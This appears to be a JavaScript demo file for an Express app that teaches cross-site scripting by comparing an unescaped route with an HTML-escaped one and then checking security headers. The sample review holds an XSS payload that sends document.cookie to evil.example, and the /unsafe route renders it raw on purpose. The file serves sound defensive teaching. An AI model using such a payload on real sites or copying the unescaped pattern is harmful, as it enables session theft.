// file: demos/xss.mjs
import express from 'express';
import { securityHeaders } from '../src/middleware/security.js';

const escapeHtml = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);
const review = { author: 'Ravi', text: '<img src=x onerror="fetch(`https://evil.example/?c=`+document.cookie)">' };

const app = express();
app.get('/unsafe', (req, res) => res.send(`<p>${review.author}: ${review.text}</p>`));
app.get('/escaped', (req, res) => res.send(`<p>${escapeHtml(review.author)}: ${escapeHtml(review.text)}</p>`));
app.get('/api/review', securityHeaders(), (req, res) => res.json(review));   // JSON API with strict headers

const server = app.listen(0, async () => {
  const b = `http://localhost:${server.address().port}`;
  console.log('unsafe :', await (await fetch(`${b}/unsafe`)).text());
  console.log('escaped:', await (await fetch(`${b}/escaped`)).text());
  const api = await fetch(`${b}/api/review`);
  console.log('JSON API content-type:', api.headers.get('content-type'));
  console.log('CSP:', api.headers.get('content-security-policy'));
  console.log('nosniff:', api.headers.get('x-content-type-options'));
  server.close();
});
